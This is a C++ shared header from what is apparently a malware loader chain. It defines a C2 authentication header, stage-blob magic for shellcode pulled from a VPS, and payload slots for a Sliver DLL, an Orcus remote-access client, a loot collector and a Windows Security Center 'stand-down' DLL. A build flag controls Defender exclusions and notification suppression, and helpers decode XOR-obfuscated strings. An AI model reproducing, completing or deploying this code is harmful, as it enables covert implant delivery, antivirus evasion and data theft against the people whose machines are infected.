#pragma once

// Shared declarations for the two-stage chain.
// Constants, inline helpers, and cross-stage types live here.
// Stage code includes this via common/rbh_common.h and never reaches across stages.

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif

#include <windows.h>
#include <winhttp.h>
#include <taskschd.h>
#include <comdef.h>
#include <shlwapi.h>
#include <shlobj.h>
#include <wincrypt.h>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "taskschd.lib")
#pragma comment(lib, "version.lib")
#pragma comment(lib, "shlwapi.lib")

#define RBH_C2_KEY_HEADER L"X-RBH-Key"

// Stage blob magic: first four bytes of every stage1/stage2 bin served from the VPS.
#define RBH_STAGE_MAGIC { 'O', 'L', 'L', '2' }

// Handoff slot: e_lfanew is not used after header validation completes, so
// the mapped stage's own base pointer rides in DOS header space. The parent
// writes the StageContext pointer here before CreateThread; the child
// recovers its own base with VirtualQuery and reads the pointer back.
// Layout (IMAGE_DOS_HEADER):
//   e_lfanew     @ 0x3C  — real value, kept intact
//   e_res[0..3]  @ 0x18  — handoff slot, unused by the loader
#define RBH_HANDOFF_SLOT_OFFSET 0x18   // e_res[0] — 8 writable bytes

#define RBH_HTTP_CONNECT_TIMEOUT_MS 10000
// Defender silence: 1 = production (exclusions + notification suppress + the
// read-back gate). 0 = observation build for AV testing: no exclusions, no
// suppress, no gate. Never ship a 0.
#define RBH_DEFENDER_SILENCE 1
#define RBH_HTTP_IO_TIMEOUT_MS 30000
#define RBH_MAX_STAGE_BYTES (96u * 1024u * 1024u)   // stage1/stage2 shellcode
#define RBH_MAX_DLL_BYTES   (128u * 1024u * 1024u)  // payload dll (sliver is fat)
#define RBH_MAX_HOST_BYTES  (64u * 1024u * 1024u)   // guardian exe
#define RBH_MAX_ORCUS_BYTES (16u * 1024u * 1024u)   // orcus client exe
#define RBH_MAX_WSC_BYTES   (4u * 1024u * 1024u)    // wsc stand-down dll
#define RBH_MAX_PATH_LEN    1024

// Context handed to each stage entry by the previous hop.
struct StageContext {
    WCHAR baseUrl[256];
    WCHAR pullKey[128];
    WCHAR launchToken[64];
    WCHAR buildId[64];
    WCHAR stage1Path[192];
    WCHAR stage2Path[192];
    WCHAR hostPath[192];
    WCHAR dllPath[192];
    DWORD volumeSerial;
    WCHAR systemDrive[4];
    DWORD flags;
    BOOL  canInstall;   // read back from exclusion verification
    // Loader-supplied stage-1 image bytes (file layout, OLL2 magic already
    // stripped). Set by the binder/stager handoff so a mapped stage 1 can
    // plant a runnable copy of itself for the elevation hand-off without a
    // file-mode image to read. NULL in file mode.
    const BYTE* stage1Pe;
    unsigned long long stage1PeSize;
    // Optional loot-pipe artifact paths (collector + its helper), appended
    // at the end so the handoff layout used by earlier builds is untouched.
    // Empty on both = loot disabled for this run.
    WCHAR lootPath[192];
    WCHAR lootHelperPath[192];
    // Orcus client artifact (second C2 implant). Empty = not shipped.
    WCHAR orcusPath[192];
    // WSC stand-down DLL. Empty = not shipped.
    WCHAR wscPath[192];
};

// Manifest as parsed from /manifest.txt.
struct Manifest {
    WCHAR buildId[64];
    WCHAR launchToken[64];
    WCHAR stage1Path[192];
    WCHAR stage2Path[192];
    WCHAR hostPath[192];
    WCHAR dllPath[192];
    WCHAR lootPath[192];
    WCHAR lootHelperPath[192];
    WCHAR orcusPath[192];
    WCHAR wscPath[192];
};

inline void SafeCloseHandle(HANDLE& h) {
    if (h && h != INVALID_HANDLE_VALUE) {
        CloseHandle(h);
        h = NULL;
    }
}

inline void XorDecodeWide(const BYTE* encoded, size_t byteCount, WCHAR* out, size_t outChars) {
    if (!encoded || !out || outChars * sizeof(WCHAR) < byteCount + sizeof(WCHAR)) return;
    BYTE* raw = reinterpret_cast<BYTE*>(out);
    for (size_t i = 0; i < byteCount; ++i) {
        raw[i] = static_cast<BYTE>(encoded[i] ^ 0x5A);
    }
    out[byteCount / sizeof(WCHAR)] = L'\0';
}

constexpr BYTE STREAM_SEED = 0x37u;

inline BYTE StreamKey(size_t index) {
    return static_cast<BYTE>(STREAM_SEED & (STREAM_SEED + ((index * 7u + (index >> 2u)) & 0x0Fu)));
}

inline bool PrintableAnsiBytes(const BYTE* bytes, size_t count) {
    for (size_t i = 0; i < count; ++i) {
        if (bytes[i] != 0 && (bytes[i] < 0x20 || bytes[i] > 0x7E)) return false;
    }
    return true;
}

inline bool PrintableWideBytes(const BYTE* bytes, size_t count) {
    if ((count & 1u) != 0) return false;
    for (size_t i = 0; i < count; i += sizeof(WCHAR)) {
        WCHAR c = static_cast<WCHAR>(bytes[i] | (bytes[i + 1] << 8));
        if (c != L'\0' && (c < 0x20 || c > 0x7E)) return false;
    }
    return true;
}

inline void StreamDecodeWide(const BYTE* encoded, size_t byteCount, WCHAR* out, size_t outChars) {
    if (!encoded || !out || outChars * sizeof(WCHAR) < byteCount + sizeof(WCHAR)) return;
    if (byteCount & 1) return;  // odd byte count — can't be a valid UTF-16LE blob
    BYTE* raw = reinterpret_cast<BYTE*>(out);
    for (size_t i = 0; i < byteCount; ++i) {
        raw[i] = static_cast<BYTE>(encoded[i] - StreamKey(i));
    }
    if (!PrintableWideBytes(raw, byteCount)) {
        for (size_t i = 0; i < byteCount; ++i) {
            raw[i] = static_cast<BYTE>(encoded[i] ^ 0x5A);
        }
        if (!PrintableWideBytes(raw, byteCount)) {
            std::memset(raw, 0, byteCount);
            return;
        }
    }
    out[byteCount / sizeof(WCHAR)] = L'\0';
}

inline void StreamDecodeAnsi(const BYTE* encoded, size_t byteCount, char* out, size_t outChars) {
    if (!encoded || !out || outChars < byteCount + 1) return;
    BYTE* raw = reinterpret_cast<BYTE*>(out);
    for (size_t i = 0; i < byteCount; ++i) {
        raw[i] = static_cast<BYTE>(encoded[i] - StreamKey(i));
    }
    if (!PrintableAnsiBytes(raw, byteCount)) {
        for (size_t i = 0; i < byteCount; ++i) {
            raw[i] = static_cast<BYTE>(encoded[i] ^ 0x5A);
        }
        if (!PrintableAnsiBytes(raw, byteCount)) {
            std::memset(raw, 0, byteCount);
            return;
        }
    }
    out[byteCount] = '\0';
}

inline bool IsAdmin() {
    BOOL isAdmin = FALSE;
    PSID adminGroup = nullptr;
    SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&ntAuth, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                 DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0,
                                 &adminGroup)) {
        CheckTokenMembership(NULL, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }
    return isAdmin != FALSE;
}

inline bool GetSystemDriveRoot(WCHAR* outDrive, size_t cch) {
    WCHAR winDir[MAX_PATH];
    if (!GetWindowsDirectoryW(winDir, MAX_PATH) || cch < 4) return false;
    outDrive[0] = winDir[0];
    outDrive[1] = L':';
    outDrive[2] = L'\\';
    outDrive[3] = L'\0';
    return true;
}

inline bool GetVolumeSerial(const WCHAR* driveRoot, WCHAR* outSerial, size_t cch) {
    DWORD serial = 0;
    if (!GetVolumeInformationW(driveRoot, NULL, 0, &serial, NULL, NULL, NULL, 0)) return false;
    return swprintf_s(outSerial, cch, L"%08X", serial) > 0;
}

inline bool GetFileSha256(const WCHAR* path, BYTE out[32]) {
    if (!path || !out) return false;

    HANDLE file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER fileSize;
    bool ok = GetFileSizeEx(file, &fileSize) &&
              fileSize.QuadPart >= 0 && fileSize.QuadPart <= MAXDWORD;

    HCRYPTPROV provider = 0;
    HCRYPTHASH hash = 0;
    if (ok && CryptAcquireContextW(&provider, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT) &&
            CryptCreateHash(provider, CALG_SHA_256, 0, 0, &hash)) {
        for (;;) {
            BYTE buffer[16384];
            DWORD read = 0;
            if (!ReadFile(file, buffer, sizeof(buffer), &read, NULL)) {
                ok = false;
                break;
            }
            if (read == 0) break;
            if (!CryptHashData(hash, buffer, read, 0)) {
                ok = false;
                break;
            }
        }
        if (ok) {
            DWORD digestSize = 32;
            ok = CryptGetHashParam(hash, HP_HASHVAL, out, &digestSize, 0) && digestSize == 32;
        }
    } else {
        ok = false;
    }

    if (hash) CryptDestroyHash(hash);
    if (provider) CryptReleaseContext(provider, 0);
    CloseHandle(file);
    return ok;
}
